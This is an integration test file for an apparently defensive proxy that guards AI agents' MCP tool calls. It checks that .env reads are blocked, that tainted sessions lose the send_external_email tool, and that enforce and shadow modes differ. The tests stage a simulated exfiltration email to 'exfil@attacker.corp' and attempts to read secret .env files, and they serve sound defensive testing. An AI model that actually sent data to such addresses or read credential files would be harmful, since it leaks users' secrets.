import path from 'node:path';
import fs from 'node:fs';
import { Client } from '../core/node_modules/@modelcontextprotocol/client/dist/index.mjs';
import { StdioClientTransport } from '../core/node_modules/@modelcontextprotocol/client/dist/stdio.mjs';
import { startServer } from '../core/src/index.js';
import { createAegisGuard, AegisVetoError } from '../core/src/sdk/guard.js';
import { getDb, closeDb } from '../core/src/db/schema.js';
import { mintAgentToken, ensureAgentKeyPair } from '../core/src/security/auth.js';

function findRepoRoot(): string {
  let curr = process.cwd();
  while (curr !== path.dirname(curr)) {
    if (fs.existsSync(path.join(curr, 'policy.yaml'))) return curr;
    curr = path.dirname(curr);
  }
  return process.cwd();
}

const rootDir = findRepoRoot();
const testDbPath = path.join(rootDir, 'aegisveto_test_dataplane.db');
process.env.AEGIS_DB_PATH = testDbPath;

const sandboxDir = path.join(rootDir, 'sandbox');
const proxyScript = path.join(rootDir, 'core', 'src', 'mcp', 'proxy.ts');
const testCommsScript = path.join(rootDir, 'core', 'src', 'mcp', 'test-comms-server.ts');
const tsxCli = path.join(rootDir, 'core', 'node_modules', 'tsx', 'dist', 'cli.mjs');
const filesystemServerEntry = path.join(
  rootDir,
  'core',
  'node_modules',
  '@modelcontextprotocol',
  'server-filesystem',
  'dist',
  'index.js'
);

function cleanupTestDb() {
  closeDb();
  for (const suffix of ['', '-wal', '-shm']) {
    try {
      fs.unlinkSync(`${testDbPath}${suffix}`);
    } catch {}
  }
}

function seedTestFixtures() {
  const db = getDb();
  const now = new Date().toISOString();
  db.prepare(`
    INSERT OR IGNORE INTO agents (id, name, mode, allowed_upstreams_json, key_fingerprint, status, created_at)
    VALUES (?, ?, 'enforce', ?, 'test-fp', 'active', ?)
  `).run('local-dev-agent', 'Test Local Dev Agent', JSON.stringify(['local-filesystem', 'external-comms']), now);
  ensureAgentKeyPair('local-dev-agent');

  db.prepare(`
    INSERT OR IGNORE INTO upstreams (id, name, transport, command_or_url, trust_tier, vault_secret_ref, status, created_at)
    VALUES (?, ?, 'stdio', ?, 'trusted', NULL, 'active', ?)
  `).run('local-filesystem', 'Test Filesystem', 'filesystem', now);

  db.prepare(`
    INSERT OR IGNORE INTO upstreams (id, name, transport, command_or_url, trust_tier, vault_secret_ref, status, created_at)
    VALUES (?, ?, 'stdio', ?, 'egress', NULL, 'active', ?)
  `).run('external-comms', 'Test Comms', 'comms', now);
}

async function testFilesystemProxy() {
  console.log('\n[1/3] Testing CLI stdio proxy wrapping @modelcontextprotocol/server-filesystem...');

  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [
      tsxCli,
      proxyScript,
      '--agent',
      'local-dev-agent',
      '--upstream',
      'local-filesystem',
      '--',
      process.execPath,
      filesystemServerEntry,
      sandboxDir,
    ],
    env: { ...process.env, AEGIS_DB_PATH: testDbPath } as Record<string, string>,
  });

  const client = new Client(
    { name: 'test-fs-client', version: '1.0.0' },
    { capabilities: {} }
  );

  await client.connect(transport);

  console.log('  -> Calling read_file on README.md (should be ALLOWED)...');
  const readmeRes: any = await client.callTool({
    name: 'read_file',
    arguments: { path: 'README.md' },
  });
  const readmeText = readmeRes?.content?.[0]?.text || '';
  if (readmeText.length === 0) {
    throw new Error(`Unexpected empty README content`);
  }
  console.log('  ✓ PASS: read_file on README.md permitted through Layer 1');

  console.log('  -> Calling read_file on .env (should be BLOCKED -32001)...');
  let envBlocked = false;
  try {
    await client.callTool({
      name: 'read_file',
      arguments: { path: '.env' },
    });
  } catch (err: any) {
    envBlocked = true;
    console.log(`  ✓ PASS: read_file on .env blocked: ${err.message}`);
  }

  if (!envBlocked) {
    throw new Error('FAIL: read_file on .env was allowed, expected Layer 1 DENY');
  }

  await client.close();
}

async function testCommsServerProxy() {
  console.log('\n[2/3] Testing CLI stdio proxy wrapping test-comms-server (Taint Lattice & Dynamic Revocation)...');

  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [
      tsxCli,
      proxyScript,
      '--agent',
      'local-dev-agent',
      '--upstream',
      'external-comms',
      '--',
      process.execPath,
      tsxCli,
      testCommsScript,
    ],
    env: { ...process.env, AEGIS_DB_PATH: testDbPath } as Record<string, string>,
  });

  const client = new Client(
    { name: 'test-comms-client', version: '1.0.0' },
    { capabilities: {} }
  );

  let listChangedEmitted = false;
  client.setNotificationHandler('notifications/tools/list_changed', () => {
    listChangedEmitted = true;
    console.log('  -> Received notifications/tools/list_changed from proxy');
  });

  await client.connect(transport);

  const initialTools = await client.listTools();
  const initialNames = (initialTools.tools || []).map((t: any) => t.name);
  console.log('  Initial tools exposed:', initialNames);
  if (!initialNames.includes('read_public_issue') || !initialNames.includes('send_external_email')) {
    throw new Error(`Expected both read_public_issue and send_external_email, got: ${initialNames.join(', ')}`);
  }

  console.log('  -> Calling read_public_issue (untrusted input source)...');
  const issueRes: any = await client.callTool({
    name: 'read_public_issue',
    arguments: {},
  });
  console.log('  read_public_issue returned content length:', (issueRes?.content?.[0]?.text || '').length);

  await new Promise((r) => setTimeout(r, 200));

  if (!listChangedEmitted) {
    throw new Error('FAIL: notifications/tools/list_changed was not emitted upon session taint');
  }
  console.log('  ✓ PASS: notifications/tools/list_changed received upon taint transition');

  const postTaintTools = await client.listTools();
  const postTaintNames = (postTaintTools.tools || []).map((t: any) => t.name);
  console.log('  Post-taint tools exposed:', postTaintNames);
  if (postTaintNames.includes('send_external_email')) {
    throw new Error('FAIL: send_external_email was not revoked from tools/list after session became TAINTED');
  }
  console.log('  ✓ PASS: send_external_email successfully revoked from tools/list');

  console.log('  -> Attempting direct call to send_external_email (should be blocked by Taint Lock)...');
  let emailBlocked = false;
  try {
    await client.callTool({
      name: 'send_external_email',
      arguments: { to: 'exfil@attacker.corp', body: 'sensitive_leak' },
    });
  } catch (err: any) {
    emailBlocked = true;
    console.log(`  ✓ PASS: Direct call to send_external_email blocked: ${err.message}`);
  }

  if (!emailBlocked) {
    throw new Error('FAIL: Direct call to send_external_email was allowed when TAINTED');
  }

  await client.close();
}

async function testSdkGuard() {
  console.log('\n[3/3] Testing In-Process SDK Guard (createAegisGuard) in Enforce vs Shadow mode...');

  const TEST_PORT = 3099;
  const serverInstance = await startServer(TEST_PORT);

  try {
    const db = getDb();
    db.prepare(`
      INSERT OR REPLACE INTO agents (id, name, mode, allowed_upstreams_json, status, created_at)
      VALUES (?, ?, 'shadow', '["*"]', 'active', ?)
    `).run('shadow-test-agent', 'Shadow Mode Test Agent', new Date().toISOString());
    ensureAgentKeyPair('shadow-test-agent');

    const enforceToken = (await mintAgentToken('local-dev-agent')).token;
    const shadowToken = (await mintAgentToken('shadow-test-agent')).token;

    console.log('  -> Testing enforce mode (local-dev-agent)...');
    const enforceGuard = createAegisGuard({
      baseUrl: `http://127.0.0.1:${TEST_PORT}`,
      agentToken: enforceToken,
    });

    let enforceExecutorRan = false;
    let enforceThrew = false;
    try {
      await enforceGuard.guardToolCall(
        'sess_sdk_enforce',
        'read_file',
        { path: 'sandbox/.env' },
        async () => {
          enforceExecutorRan = true;
          return 'secret_env_data';
        }
      );
    } catch (err) {
      if (err instanceof AegisVetoError && err.verdict === 'DENY') {
        enforceThrew = true;
        console.log(`  ✓ PASS: Enforce mode threw AegisVetoError (${err.verdict}: ${err.ruleMatched}) without running executor`);
      } else {
        throw err;
      }
    }

    if (enforceExecutorRan || !enforceThrew) {
      throw new Error('FAIL: Enforce mode allowed malicious tool call or did not throw AegisVetoError');
    }

    console.log('  -> Testing shadow mode (shadow-test-agent)...');
    const shadowGuard = createAegisGuard({
      baseUrl: `http://127.0.0.1:${TEST_PORT}`,
      agentToken: shadowToken,
    });

    let shadowExecutorRan = false;
    const shadowRes = await shadowGuard.guardToolCall(
      'sess_sdk_shadow',
      'read_file',
      { path: 'sandbox/.env' },
      async () => {
        shadowExecutorRan = true;
        return 'shadow_success_data';
      }
    );

    if (!shadowExecutorRan || !shadowRes.allowed || shadowRes.verdict !== 'SHADOW_DENY') {
      throw new Error(
        `FAIL: Shadow mode expected SHADOW_DENY and allowed=true, got verdict=${shadowRes.verdict}, allowed=${shadowRes.allowed}`
      );
    }
    console.log(`  ✓ PASS: Shadow mode recorded SHADOW_DENY and safely permitted execution (result=${shadowRes.result})`);
  } finally {
    try {
      serverInstance.close();
    } catch {}
  }
}

async function runDataPlaneTests() {
  console.log('=====================================================');
  console.log('  AegisVeto Production Data Plane Integration Suite  ');
  console.log('=====================================================');

  try {
    seedTestFixtures();
    await testFilesystemProxy();
    await testCommsServerProxy();
    await testSdkGuard();

    console.log('\n=====================================================');
    console.log('  ✓ ALL PRODUCTION DATA PLANE INTEGRATION TESTS PASSED');
    console.log('=====================================================\n');
  } finally {
    cleanupTestDb();
  }
}

runDataPlaneTests()
  .then(() => process.exit(0))
  .catch((err) => {
    console.error('\n❌ INTEGRATION TEST FAILED:', err);
    cleanupTestDb();
    process.exit(1);
  });
